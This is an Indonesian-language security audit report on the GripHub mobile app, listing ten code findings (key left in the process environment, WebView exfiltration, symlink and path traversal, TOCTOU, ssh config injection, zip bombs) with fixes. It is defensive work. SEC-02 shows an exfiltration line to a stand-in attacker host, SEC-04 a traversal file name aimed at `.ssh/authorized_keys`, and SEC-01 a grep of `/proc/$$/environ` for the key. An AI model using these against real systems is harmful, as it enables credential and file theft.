# 02 — Keamanan Kode (command injection, traversal, XSS/WebView, penyimpanan, TOCTOU)

- **Repo:** `/tmp/opencode/griphub-audit` @ `9f6c700` (read-only; tidak ada file repo yang diubah)
- **Lingkup:** keamanan kode aplikasi — eksekusi proses (`Process.run`, `Process.start`, `spawn`, `ProcessBuilder`), path traversal, WebView/XSS, penyimpanan file/prefs, validasi input di boundary (intent, share, file picker, socket), symlink/TOCTOU, izin file.
- **Di luar lingkup:** secret hardcoded, permission manifest, CVE dependency, prompt injection agent.
- **Catatan tumpang tindih:** temuan token di `~/.gitconfig`, SSH key plaintext, `backupKey` plaintext, dan pewarisan token ke `process.env` sudah dibahas di `03-secrets.md` (SECR-02/03/04/05) dan `07-ai-agent.md` (AGT-01/06); tidak diduplikasi di sini, tetapi saling memperkuat temuan SEC-01.
- **Metode:** grep `Process.run`/`exec`/`spawn`/`File(`/`writeFile`/`SharedPreferences`; baca `SecureKey.kt`, `secure.ts`, `state.ts`, `fs.ts`, `preview.ts`, `transport.ts`, `jobs.ts`, `verify.ts`, `gitops.ts`, `gitsafe.ts`, `autobackup.ts`, `BridgeActivity.kt`, `Panel.kt`, `MainActivity.kt`, `Updater.kt`, lalu telusuri input eksternal (intent/share/file picker/URL) sampai sink.

---

## SEC-01 — Kunci master store tetap berada di environment proses host (bukan benar-benar terhapus)

- **Severity:** High
- **Lokasi:** `agent/src/secure.ts:22-26`, `android/app/src/main/kotlin/id/griphub/agent/BridgeActivity.kt:178-180`
- **Masalah:** Kunci 32 byte (`GRIPHUB_STORE_KEY`) diberikan lewat environment saat host Node dijalankan. `secure.ts` lalu memanggil `delete process.env.GRIPHUB_STORE_KEY` dan berkomentar bahwa ini "keeps the master key out of every shell". Namun menghapus variabel dari `process.env` hanya mengubah tabel environment di userspace; blok environment awal proses (yang dibaca `/proc/<pid>/environ`) umumnya masih memuat nilai aslinya. Shell/container proot berjalan dengan UID dan domain SELinux yang sama dengan host, sehingga dapat memindai `/proc/*/cmdline` + `/proc/<pid>/environ` untuk mengambil kunci.
- **Bukti:**
  - `agent/src/secure.ts:23-25` — `const hex = process.env.GRIPHUB_STORE_KEY;` / `delete process.env.GRIPHUB_STORE_KEY;` / `return hex && /^[0-9a-f]{64}$/i.test(hex) ? ...`
  - `BridgeActivity.kt:180` — `AgentRuntime.start(applicationContext, extra + ("GRIPHUB_STORE_KEY" to SecureKey.hex(applicationContext)))`
  - `AgentRuntime.kt:119-126` — `ProcessBuilder(...)` / `pb.environment().apply { putAll(env); putAll(extraEnv) }`
- **Dampak:** Kunci yang seharusnya hanya dipegang Keystore (terbungkus) dapat dipulihkan oleh kode proyek/`npm install`/shell agent yang berjalan di container, lalu dipakai mendekripsi `integrations.json`, `custom-providers.json`, `mcp.json`, dan `auto-backup.json` (AES-256-GCM `enc1:`). Ini membatalkan klaim README:32 bahwa kredensial dilindungi kunci Keystore terhadap "copy of the app's files".
- **Perbaikan:** Jangan pernah menaruh kunci di environment. Kirim kunci sekali lewat pipe/stdin privat (mis. baris pertama JSONL khusus sebelum perintah lain), konsumsi di host, lalu jangan teruskan ke `process.env`. Alternatif: baca kunci dari file descriptor yang diwariskan (`GRIPHUB_STORE_FD`) dan tutup segera. Uji dengan `tr '\0' '\n' </proc/$$/environ | grep STORE_KEY` dari dalam box dan pastikan kosong.
- **Confidence:** Sedang — perilaku `/proc/pid/environ` perlu diverifikasi pada perangkat/API target (SELinux/hidepid), tetapi kode memang hanya menghapus dari `process.env`, bukan dari blok environment proses.

---

## SEC-02 — HTML proyek yang dipratinjau dapat membaca seluruh file non-dot di root preview lalu mengeksfiltrasinya

- **Severity:** Medium
- **Lokasi:** `lib/ui/preview_screen.dart:73-86`, `agent/src/preview.ts:108,168-200`, `lib/ui/preview_open.dart:47-49`
- **Masalah:** `HtmlPreviewScreen` mengaktifkan JavaScript tanpa pembatasan (`JavaScriptMode.unrestricted`) dan `setAllowFileAccess(true)` untuk semua preview. Pada mode server, halaman dimuat dari `http://127.0.0.1:<port>/<token>/...` sehingga halaman memiliki **origin yang sama** dengan server preview dan mengetahui token dari `location.href`. Halaman apa pun di folder proyek dapat memanggil `fetch()` ke file lain di root yang sama (selain yang diawali titik), lalu mengirim isinya keluar memakai `navigator.sendBeacon`/`<img src=https://attacker/?d=...>`. Server preview tidak mengirim CSP/sandbox (`preview.ts:193-200`).
- **Bukti:**
  - `lib/ui/preview_screen.dart:74` — `..setJavaScriptMode(JavaScriptMode.unrestricted)`
  - `lib/ui/preview_screen.dart:85` — `platform.setAllowFileAccess(true);`
  - `agent/src/preview.ts:168` — `if (parts[0] !== "" || parts[1] !== e.token) return this.fail(res, 404);`
- **Dampak:** Clone repo tak tepercaya lalu "Preview" `index.html`-nya: skrip di halaman dapat membaca `config/secrets.yaml`, `.env` tidak (dot ditolak), kunci/konfigurasi non-dot lain di proyek, dan mengirimkannya ke internet. Pada mode HP, `baseUrl` adalah `file://...`; pembacaan lintas-file oleh JS dibatasi WebView (`allowFileAccessFromFileURLs` default false), tetapi `setAllowFileAccess(true)` tetap memperluas permukaan (navigasi/`<img>` ke file lokal) dan perlu diverifikasi pada versi WebView target.
- **Perbaikan:** Matikan JavaScript secara default dan beri opsi "Run scripts in preview" yang eksplisit; batasi navigasi (`NavigationDelegate.onNavigationRequest`) ke origin preview; kirim header `Content-Security-Policy: sandbox allow-scripts; connect-src 'none'; form-action 'none'; base-uri 'none'` (atau sajikan tiap preview di origin unik tanpa akses same-origin), dan pertimbangkan `setAllowFileAccess(false)` saat mode lokal kecuali benar-benar diperlukan.
- **Confidence:** Tinggi untuk mode server (same-origin + token di URL); sedang untuk jalur `file://` lokal (perlu uji WebView).

---

## SEC-03 — Restore backup menulis lewat symlink dan menerima path workspace apa pun (termasuk `.git/hooks`)

- **Severity:** Medium
- **Lokasi:** `agent/src/host.ts:1996-2014`, `agent/src/autobackup.ts:1018-1035`
- **Masalah:** Restore zip memvalidasi hanya komponen `..`, lalu `join(base, rel)` dan langsung `writeFileSync`/`openSync(..., "w")` tanpa `lstat` pada parent. Bila di workspace sudah ada symlink (proyek bisa membuatnya, atau agent menulisnya), entri backup `workspace/<symlink>/...` menulis ke target symlink di luar workspace. Selain itu root `workspace/` menerima path tersembunyi seperti `.git/hooks/*` atau `.git/config`, sehingga backup yang dipilih pengguna dapat menanam hook/konfigurasi yang dieksekusi saat git dijalankan pengguna di terminal/box.
- **Bukti:**
  - `agent/src/host.ts:2012-2014` — `const target = join(base, rel);` / `mkdirSync(dirname(target), { recursive: true });` / `writeFileSync(target, e.data);`
  - `agent/src/autobackup.ts:1034` — `const fd = openSync(target, "w", root === "home" ? 0o600 : 0o644);`
- **Dampak:** Penimpaan file di luar workspace (tergantung symlink yang ada) dan/atau penanaman `.git/hooks`, `.git/config`, `.env` di proyek dari file zip yang tidak tepercaya; hook git dapat mengeksekusi kode sebagai user agent saat git dipakai. Pada restore backup server, snapshot diautentikasi GCM, tetapi server memegang kunci sehingga server yang disusupi dapat menyiapkan isi backup.
- **Perbaikan:** Sebelum menulis, resolve parent dengan `realpath`, tolak bila hasilnya di luar `base`; tolak komponen yang diawali titik untuk root `workspace` (kecuali daftar putih eksplisit), terutama `.git/`; gunakan `open(..., O_NOFOLLOW|O_CREAT|O_EXCL)` untuk file baru dan `lstat` parent; verifikasi tidak ada symlink di setiap komponen.
- **Confidence:** Tinggi untuk perilaku `writeFileSync` mengikuti symlink; dampak aktual bergantung adanya symlink di workspace.

---

## SEC-04 — Nama file dari pemilih dokumen dipakai mentah sebagai path tujuan (traversal lokal)

- **Severity:** Low
- **Lokasi:** `lib/ui/chat_extras.dart:169`, `lib/ui/files_screen.dart:479`
- **Masalah:** `preparePrompt` menyusun target upload sebagai `'$dir/${stamp}_${i}_${a.name}'` dan `_import` memakai `_join(_dir, f.name)` tanpa menyaring `/`, `\`, atau `..` pada `name`. `Attachment.name` berasal dari `PlatformFile.name` (file picker/DocumentProvider) dan dari draft yang dipersist. Di `LocalFs`, `upload()` adalah `File(phonePath).copy(targetPath)` tanpa fence root, sehingga nama seperti `../../files/home/.ssh/authorized_keys` dapat menulis di luar `.attachments`/folder tujuan. Di mode server, `fs` server menolak path di luar root (mitigasi ada).
- **Bukti:**
  - `lib/ui/chat_extras.dart:169` — `final target = '$dir/${stamp}_${i}_${a.name}';`
  - `lib/ui/files_screen.dart:479` — `var target = _join(_dir, f.name);`
  - `lib/agent/agent_fs.dart:269-272` — `Future<void> upload(...) { ... await File(phonePath).copy(targetPath); }`
- **Dampak:** Dokumen dari provider jahat (atau nama yang tidak lazim) dapat menimpa file app-private yang dapat ditulis, mis. konfigurasi proyek atau file di HOME, saat pengguna mengirim lampiran/mengimpor file.
- **Perbaikan:** Selalu `basename`/sanitasi nama (`replaceAll(RegExp(r'[^A-Za-z0-9._ -]'), '_')`), tolak `.`/`..`/nama kosong, dan verifikasi path hasil resolve tetap di dalam folder tujuan sebelum `copy`. Lakukan juga di `LocalFs.upload` sebagai pertahanan berlapis.
- **Confidence:** Sedang–Rendah (perlu verifikasi apakah `file_picker` sudah menormalkan `PlatformFile.name` menjadi basename di Android; sink path-nya sendiri tidak memiliki validasi).

---

## SEC-05 — TOCTOU antara pemeriksaan `realpath` dan pembukaan file (fs & preview)

- **Severity:** Low
- **Lokasi:** `agent/src/fs.ts:14-15,229-235`, `agent/src/preview.ts:173-177,202`
- **Masalah:** Kedua modul melakukan `realpath`/`isInside` lalu membuka file berdasarkan path string pada langkah terpisah. Penyerang dengan akses tulis ke folder (agent shell di UID yang sama, atau proses lokal lain) dapat menukar path dengan symlink di antara cek dan `open`/`createReadStream`, sehingga file di luar root tetap terbaca. `fs.ts` mendokumentasikan batas ini secara eksplisit, tetapi tetap merupakan jalur keluar fence pada deployment server multi-user.
- **Bukti:**
  - `agent/src/fs.ts:235` — `const handle = await open(real, constants.O_RDONLY | constants.O_NONBLOCK);` (setelah `existing()` di baris 232)
  - `agent/src/preview.ts:176-177` — `real = await realpath(join(e.dir, ...rel));` / `if (!isInside(real, e.dir)) return this.fail(res, 404);`
  - `agent/src/preview.ts:202` — `const stream = createReadStream(real);`
- **Dampak:** Pada server yang dipakai bersama, symlink swap dapat membuat preview/fs membaca file di luar workspace (mis. kunci SSH user lain) bila permission filesystem mengizinkan. Di HP, penyerang adalah agent sendiri yang sudah punya shell (eskalasi terbatas).
- **Perbaikan:** Buka dengan `O_NOFOLLOW`, lalu verifikasi inode/handle (`fstat`) berada di root yang sama sebelum membaca; untuk preview gunakan `open` + `fstat` + stream dari fd, atau `realpath` diulang setelah open dan bandingkan `dev/ino`.
- **Confidence:** Tinggi (race-nya nyata dan terdokumentasi); dampak praktis rendah karena prasyarat akses tulis.

---

## SEC-06 — Link di catatan rilis membuka URI apa pun tanpa allowlist skema

- **Severity:** Low
- **Lokasi:** `lib/ui/update_sheet.dart:184-188`, `lib/ui/links.dart:69-80`
- **Masalah:** Markdown catatan rilis (diambil dari body GitHub Release) memakai `onTapLink` yang langsung memanggil `agent.client.openUrl(href)`, melewati `openableUri`/`openLink` yang membatasi ke `http/https/mailto/tel`. `openUrl` di Android melakukan `Intent(ACTION_VIEW, Uri.parse(...))` untuk skema apa pun. Body rilis berasal dari API GitHub dan dapat berubah tanpa update aplikasi (akun/repo disusupi atau aset rilis dimanipulasi).
- **Bukti:**
  - `lib/ui/update_sheet.dart:186-188` — `onTapLink: (_, href, _) {` / `if (href != null) agent.client.openUrl(href);`
  - `lib/ui/links.dart:72-79` — `switch (u.scheme.toLowerCase()) { case 'http' || 'https': ... case 'mailto' || 'tel': ... default: return null; }`
  - `BridgeActivity.kt:330-332` — `startActivity(Intent(Intent.ACTION_VIEW, Uri.parse(call.arguments as String)))`
- **Dampak:** Tautan `file:///data/data/...`, `intent://...#Intent;...end`, atau skema lain dari catatan rilis dapat membuka komponen/aplikasi lain atau file lokal dengan satu ketukan pengguna.
- **Perbaikan:** Gunakan `openLink(context, href)` (allowlist `openableUri`) seperti `MarkdownText`; bila perlu dukungan link internal, tangani skema khusus secara eksplisit.
- **Confidence:** Tinggi untuk bypass allowlist; dampak aktual terbatas pada satu ketukan pengguna dan isi rilis.

---

## SEC-07 — Nilai Host/User dari form server ditulis mentah ke `~/.ssh/config`

- **Severity:** Low
- **Lokasi:** `agent/src/integrations.ts:1102-1110,1137-1139`, `lib/ui/accounts_screen.dart:949-955`
- **Masalah:** `saveSshHost` hanya `.trim()` `host`/`user`; `writeSshConfig` menyisipkannya langsung ke baris `HostName ${h.host}` / `User ${h.user}`. Bila sebuah nilai mengandung newline (mis. ditempel dari clipboard ke `TextField`), nilai itu menjadi direktif ssh baru, termasuk `ProxyCommand`/`LocalCommand`, yang dieksekusi ssh saat koneksi/test.
- **Bukti:**
  - `agent/src/integrations.ts:1139` — `` `Host ${h.name}\n  HostName ${h.host}\n  User ${h.user}\n  Port ${h.port}\n ...` ``
  - `lib/ui/accounts_screen.dart:949-955` — `field(host, 'Host', ...)` / `field(user, 'User', ...)` (tanpa validator/`inputFormatters`)
- **Dampak:** Eksekusi perintah lokal sebagai user app saat `ssh_test`/deploy dijalankan, jika newline bisa masuk ke field. Ini bukan boundary eksternal (pengguna mengetik sendiri), tetapi input dapat berasal dari tempelan kode setup yang dimanipulasi.
- **Perbaikan:** Validasi `host` dengan regex yang sama seperti `SetupCode._hostOk` dan `user` dengan `_userOk` (atau tolak `[\r\n]` dan whitespace), lalu quote/escape sebelum menulis config; lebih baik tulis config lewat API yang tidak mengizinkan injeksi baris.
- **Confidence:** Rendah — perlu verifikasi apakah `TextField` satu baris di Flutter membuang `\n` saat paste; lapisan validasi tetap tidak ada.

---

## SEC-08 — Pembaca zip backup tidak membatasi ukuran/jumlah entri

- **Severity:** Low
- **Lokasi:** `agent/src/workbench.ts:550-571`
- **Masalah:** `readZip` mempercayai central directory: `count` hingga 65535, `size` hingga 4 GiB, dan `inflateRawSync` tanpa batas output. File `.zip` yang dipilih pengguna (restore backup) dapat dibuat sebagai zip bomb atau memicu `RangeError`/alokasi besar di proses host.
- **Bukti:**
  - `agent/src/workbench.ts:553-555` — `const count = buf.readUInt16LE(eocd + 10);` / `let p = buf.readUInt32LE(eocd + 16);`
  - `agent/src/workbench.ts:568` — `out.push({ name, data: method === 8 ? inflateRawSync(raw) : Buffer.from(raw) });`
- **Dampak:** Host kehabisan memori/terhenti saat restore (DoS lokal), atau exception yang tidak tertangani bila buffer lebih pendek dari yang diklaim.
- **Perbaikan:** Batasi jumlah entri, ukuran total hasil, dan ukuran per entri; gunakan `inflateRawSync(raw, { maxOutputLength: ... })`; validasi `p`, `nameLen`, `local`, dan `size` terhadap panjang buffer sebelum `read/subarray`.
- **Confidence:** Tinggi.

---

## SEC-09 — Backup manual ditulis sebagai ZIP plaintext ke folder Download bersama

- **Severity:** Info
- **Lokasi:** `agent/src/host.ts:1921-1923,1945-1970`
- **Masalah:** Berbeda dari auto-backup yang dienkripsi, `backup_create` menulis zip biasa ke `/storage/emulated/0/Download/GripHub`. Isinya mencakup `sessions/` (transkrip chat, termasuk teks/berkas yang pernah ditempel) dan workspace. File di shared storage dapat dibaca aplikasi lain yang memiliki akses storage/SAF, dan tidak dilindungi app lock.
- **Bukti:**
  - `agent/src/host.ts:1922-1923` — `const shared = "/storage/emulated/0/Download";` / `const dir = existsSync(shared) ? join(shared, "GripHub") : ...`
  - `agent/src/host.ts:1970` — `writeFileSync(path, writeZip(entries));`
- **Dampak:** Kebocoran riwayat chat/isi proyek ke aplikasi lain atau salinan cloud otomatis bila pengguna membuat backup manual dan membiarkannya di Download.
- **Perbaikan:** Enkripsi backup manual dengan kunci yang sama seperti auto-backup, atau tulis ke app-private lalu ekspor eksplisit; beri peringatan bahwa isi tidak terenkripsi; pertimbangkan `mode: 0o600` (tidak berpengaruh banyak di FUSE) dan filter dotfile sudah ada untuk workspace.
- **Confidence:** Tinggi (perilaku kode); risiko bergantung kebijakan storage perangkat.

---

## SEC-10 — `LocalFs` tidak memiliki fence root; browsing file dapat menjangkau file app-private

- **Severity:** Info
- **Lokasi:** `lib/agent/agent_fs.dart:143-144,188-192`, `lib/ui/files_screen.dart:140,151`
- **Masalah:** Di HP, semua operasi file UI memakai `LocalFs` (`dart:io`) tanpa pembatasan root, berbeda dengan `Fs` di host yang memvalidasi setiap path. `FilesScreen` dapat membuka folder mana pun yang diberikan (default `agent.cwd`), mengikuti symlink pada listing, dan `openFilePreview`/`AttachmentViewerScreen` akan membaca serta menampilkan isinya. Ini bukan eskalasi dari luar (pengguna adalah pemilik), tetapi app lock bersifat visual dan file sensitif (mis. `home/.ssh`, `home/.griphub`) dapat ditampilkan bila path/symlink diarahkan ke sana.
- **Bukti:**
  - `lib/agent/agent_fs.dart:189` — `Future<Uint8List> read(String path) => File(path).readAsBytes();`
  - `lib/agent/agent_fs.dart:152` — `await for (final e in Directory(path).list(followLinks: false))`
  - `lib/ui/files_screen.dart:151` — `late String _dir = _root;` (root dari pemanggil, default `agent.cwd`)
- **Dampak:** Defense-in-depth: tampilan file dapat membaca kunci/konfigurasi di app-private bila diarahkan via symlink/root kustom; tidak ada batas yang setara dengan `Fs` host.
- **Perbaikan:** Terapkan fence root yang sama dengan `agent/src/fs.ts` pada `LocalFs` (workspace + folder yang dipilih pengguna), atau gunakan `fs_*` host untuk semua akses file; tolak symlink yang keluar root saat listing/read.
- **Confidence:** Tinggi untuk tidak adanya fence; dampak rendah karena memerlukan interaksi pengguna.

---

## Diperiksa dan tidak ditemukan masalah material

- **Command injection Dart/Kotlin:** `Process.run`/`Process.start` di `remote_profile.dart` (ssh-keygen/ssh/rsync) memakai argv list tetap; `terminal_screen.dart:188` memakai argv dari `RemoteSetup.killTerminalArgv`; `AgentRuntime.startRemote` memakai `ProcessBuilder(argv)` tanpa shell; `port_forward.dart` argumen `-L` dibentuk dari angka. Tidak ada `shell: true`/`sh -c` dengan input eksternal di kode aplikasi.
- **Host exec:** `jobs.ts`/`verify.ts` memang menjalankan shell (fitur), `verify.ts` menyaring env rahasia (`verifyEnv`), `gitops.ts` memakai `SAFE_GIT_FLAGS` + `assertRepoConfigSafe`, `gitsafe.ts` memakai `execFile` argv; `workbench.search` menaruh query setelah `--`.
- **Android external intents:** `ShareActivity.cleanShare` dan `copyShared` membatasi ke `content://` bukan milik sendiri, `ProcessTextActivity` hanya meneruskan `EXTRA_PROCESS_TEXT`, notifikasi memakai token per-install (`Notifications.launchOf`), tidak ada deep link `VIEW/BROWSABLE`.
- **Kriptografi:** `SecureKey.kt` memakai AES-GCM dengan IV acak dari cipher dan kunci Keystore non-exportable; `secure.ts`/`autobackup.ts` memakai AES-256-GCM + IV 12 byte acak + auth tag; tidak ada IV/hardcoded key.
- **Path fence host:** `Fs` (`fs.ts`) memakai `realpath` + root list + `O_NOFOLLOW` untuk staging; `Preview` menolak dot-segmen, dotfile, non-GET/HEAD, dan symlink keluar root (TOCTOU dicatat SEC-05).
- **SQL/HTML UI:** `dbTables` meng-escape identifier; `dbQuery` adalah konsol SQL yang memang menerima SQL pengguna; markdown chat memakai `openLink` dengan allowlist skema (kecuali SEC-06); tidak ada `innerHTML`/HTML mentah di UI.
- **Transport:** socket daemon memakai direktori `0700`, socket `0600`, panjang path dibatasi, dan hanya satu klien; protokol memvalidasi objek JSON.
